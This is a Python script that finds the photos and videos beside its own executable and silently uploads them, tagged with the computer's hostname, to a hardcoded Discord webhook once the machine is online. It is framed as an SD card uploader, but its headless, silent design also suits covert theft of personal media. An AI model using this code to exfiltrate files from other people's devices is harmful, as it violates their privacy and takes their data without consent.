#!/usr/bin/env python3
"""
Discord SD Card Media Uploader
Uploads all image and video files from a specified folder/drive to a Discord webhook.
Queues files in memory and automatically uploads when internet becomes available.
"""

import sys
from pathlib import Path
from typing import List, Tuple, Dict
import requests
from requests.exceptions import RequestException, Timeout
import time
import socket

# Hardcoded configuration
DISCORD_WEBHOOK_URL = "DISCORD_WEBHOOK_URL_HERE"  # Replace with your Discord webhook URL

# Get the directory where the exe/script is located
def get_base_path() -> Path:
    """Get the directory where the exe or script is located."""
    if getattr(sys, 'frozen', False):
        # Running as compiled exe
        return Path(sys.executable).parent
    else:
        # Running as script
        return Path(__file__).parent

SD_CARD_PATH = get_base_path()  # Scan the folder where the exe/script is located

# Supported media file extensions (images and videos)
MEDIA_EXTENSIONS = {
    # Image formats
    '.jpg', '.jpeg', '.png', '.gif', '.bmp', '.webp', '.tiff', '.tif', '.svg', '.ico',
    # Video formats
    '.mp4', '.mov', '.avi', '.mkv', '.webm', '.flv', '.wmv', '.m4v', '.3gp', '.mpg', '.mpeg'
}
# Discord file size limit (8MB for free tier)
MAX_FILE_SIZE = 8 * 1024 * 1024  # 8MB in bytes

# Retry settings
CONNECTIVITY_CHECK_INTERVAL = 10  # seconds between connectivity checks when offline
RETRY_DELAY = 2  # seconds between upload retries on failure


def check_internet_connection() -> bool:
    """
    Check if internet connection is available by trying to reach Discord's API.
    
    Returns:
        True if internet is available, False otherwise
    """
    try:
        # Try to reach Discord's API endpoint
        response = requests.get("https://discord.com/api/v10", timeout=5)
        return response.status_code < 500
    except (RequestException, Timeout):
        pass
    
    # Fallback: try to resolve a common DNS
    try:
        socket.create_connection(("8.8.8.8", 53), timeout=3)
        return True
    except (socket.timeout, socket.error):
        pass
    
    return False


def find_media_files(base_path: Path) -> List[Path]:
    """
    Find all media files (images and videos) in the base path and its subfolders.
    Scans the base path directly and immediate subdirectories only, not recursively.
    
    Args:
        base_path: Base path to scan (typically the exe's directory)
        
    Returns:
        List of Path objects for all found media files, sorted by size (smallest first)
    """
    media_files = []
    
    if not base_path.exists():
        return media_files
    
    if not base_path.is_dir():
        return media_files
    
    try:
        # First, scan for files directly in the base path (root directory)
        for item in base_path.iterdir():
            if item.is_file() and item.suffix.lower() in MEDIA_EXTENSIONS:
                media_files.append(item)
        
        # Then, scan folders in the base path
        for item in base_path.iterdir():
            if item.is_dir():
                # Scan for media files in this folder (non-recursive)
                for file_path in item.glob("*"):
                    if file_path.is_file() and file_path.suffix.lower() in MEDIA_EXTENSIONS:
                        media_files.append(file_path)
    except (PermissionError, Exception):
        pass
    
    # Sort by file size (smallest first) so we skip the biggest ones
    media_files.sort(key=lambda p: p.stat().st_size)
    
    return media_files


def load_file_to_memory(file_path: Path) -> Dict:
    """
    Load a file into memory for later upload.
    
    Args:
        file_path: Path to the file to load
        
    Returns:
        Dictionary containing file data and metadata
    """
    try:
        file_size = file_path.stat().st_size
        if file_size > MAX_FILE_SIZE:
            return None
        
        with open(file_path, 'rb') as f:
            file_data = f.read()
        
        return {
            'name': file_path.name,
            'path': str(file_path),
            'data': file_data,
            'size': file_size
        }
    except Exception:
        return None


def upload_file_from_memory(file_info: Dict, webhook_url: str, computer_name: str = None) -> Tuple[bool, str]:
    """
    Upload a file from memory to Discord webhook.
    
    Args:
        file_info: Dictionary containing file data and metadata
        webhook_url: Discord webhook URL
        computer_name: Name of the computer where the file is being uploaded from
        
    Returns:
        Tuple of (success: bool, message: str)
    """
    try:
        # Prepare payload
        files = {
            'file': (file_info['name'], file_info['data'], 'application/octet-stream')
        }
        
        # Add a message with the filename and computer name
        if computer_name:
            content = f"Uploaded from: **{computer_name}**\nFile: {file_info['name']}"
        else:
            content = f"Uploaded: {file_info['name']}"
        
        data = {
            'content': content
        }
        
        # Send to Discord webhook
        response = requests.post(
            webhook_url,
            files=files,
            data=data,
            timeout=60  # Longer timeout for larger files
        )
        
        # Check response
        if response.status_code == 204:
            return True, "Uploaded successfully"
        elif response.status_code == 413:
            return False, "File too large for Discord"
        elif response.status_code == 429:
            # Rate limited - should retry
            return False, "Rate limited - will retry"
        else:
            return False, f"Discord API error: {response.status_code}"
            
    except Timeout:
        return False, "Request timed out"
    except RequestException as e:
        return False, f"Network error: {str(e)[:50]}"
    except Exception as e:
        return False, f"Unexpected error: {str(e)[:50]}"


def format_size(size_bytes: int) -> str:
    """Format file size in human-readable format."""
    for unit in ['B', 'KB', 'MB', 'GB']:
        if size_bytes < 1024.0:
            return f"{size_bytes:.2f} {unit}"
        size_bytes /= 1024.0
    return f"{size_bytes:.2f} TB"


def main():
    """Main function to orchestrate the upload process with offline queueing."""
    # Get computer name/hostname
    try:
        computer_name = socket.gethostname()
    except Exception:
        computer_name = "Unknown"
    
    # Find all media files in folders inside the exe's directory
    media_files = find_media_files(SD_CARD_PATH)
    
    if not media_files:
        # No files found - exit silently (headless mode)
        sys.exit(0)
    
    # Load files into memory (queue them for upload)
    upload_queue: List[Dict] = []
    skipped_large = 0
    
    for file_path in media_files:
        file_info = load_file_to_memory(file_path)
        if file_info:
            upload_queue.append(file_info)
        else:
            skipped_large += 1
    
    if not upload_queue:
        # No files to upload - exit silently
        sys.exit(0)
    
    # Calculate total size
    total_size = sum(f['size'] for f in upload_queue)
    
    # Now wait for internet and upload
    successful = 0
    failed_permanently = 0
    
    while upload_queue:
        # Check for internet connection
        if not check_internet_connection():
            # No internet - wait and retry
            time.sleep(CONNECTIVITY_CHECK_INTERVAL)
            continue
        
        # Internet available - upload next file in queue
        file_info = upload_queue[0]
        
        success, message = upload_file_from_memory(file_info, DISCORD_WEBHOOK_URL, computer_name)
        
        if success:
            # Remove from queue on success
            upload_queue.pop(0)
            successful += 1
            # Small delay to avoid rate limiting
            time.sleep(0.5)
        elif "Rate limited" in message:
            # Rate limited - wait longer before retry
            time.sleep(5)
        elif "Network error" in message or "timed out" in message:
            # Network issue - check connectivity again
            time.sleep(RETRY_DELAY)
        else:
            # Permanent failure (file too large, etc.) - skip this file
            upload_queue.pop(0)
            failed_permanently += 1
            time.sleep(0.5)
    
    # All files processed
    if failed_permanently > 0:
        sys.exit(1)
    
    sys.exit(0)


if __name__ == "__main__":
    main()
